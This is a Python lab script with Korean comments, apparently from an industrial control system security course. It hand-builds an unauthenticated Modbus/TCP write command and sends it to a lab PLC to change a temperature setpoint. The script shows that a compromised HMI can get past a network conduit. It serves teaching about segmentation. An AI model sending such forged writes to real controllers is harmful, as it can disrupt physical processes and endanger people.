#!/usr/bin/env python3
"""실습 11: 설정 온도를 바꾸는 Modbus/TCP 쓰기 명령(기능 코드 6)을 소켓으로 직접 만들어 보낸다.
Modbus/TCP 에는 인증이 없어서, PLC의 502번 포트에 닿기만 하면 누구의 명령이든 받아들인다.
라이브러리 없이 표준 파이썬만 쓰므로 실습실의 어느 노드에서나 돌아간다.
  docker compose ... exec pc  python3 /lab/labs/ch11/forge_write.py 950   # 내부 PC: 컨듀잇에서 막힌다
  docker compose ... exec hmi python3 /lab/labs/ch11/forge_write.py 950   # HMI가 뚫렸다면: 통과한다
"""
import socket
import struct
import sys

PLC = ("10.40.0.10", 502)
value = int(sys.argv[1]) if len(sys.argv) > 1 else 950      # 950 = 95.0°C (°C x10)

# PDU: 기능 코드 6(단일 레지스터 쓰기), 레지스터 주소 1(설정 온도), 값
pdu = struct.pack(">BHH", 6, 1, value)
# MBAP 헤더: 트랜잭션 ID, 프로토콜 ID(항상 0), 뒤따르는 바이트 수(유닛 ID + PDU), 유닛 ID
mbap = struct.pack(">HHHB", 0x2A11, 0, len(pdu) + 1, 1)
frame = mbap + pdu

try:
    s = socket.create_connection(PLC, timeout=4)
except OSError as e:
    sys.exit(f"[forge] PLC에 접속하지 못함 ({e}). 컨듀잇에서 막혔을 수 있다")
print("[forge] 보냄", frame.hex(" "))
s.sendall(frame)
reply = s.recv(256)
s.close()
print("[forge] 받음", reply.hex(" "))
if reply[7] == 6 and reply[8:12] == pdu[1:]:
    print(f"[forge] 설정 온도 {value / 10:.1f}°C 로 변경됨 (응답이 요청을 그대로 되돌려 줌)")
else:
    print("[forge] PLC가 오류로 응답함, 기능 코드", hex(reply[7]))
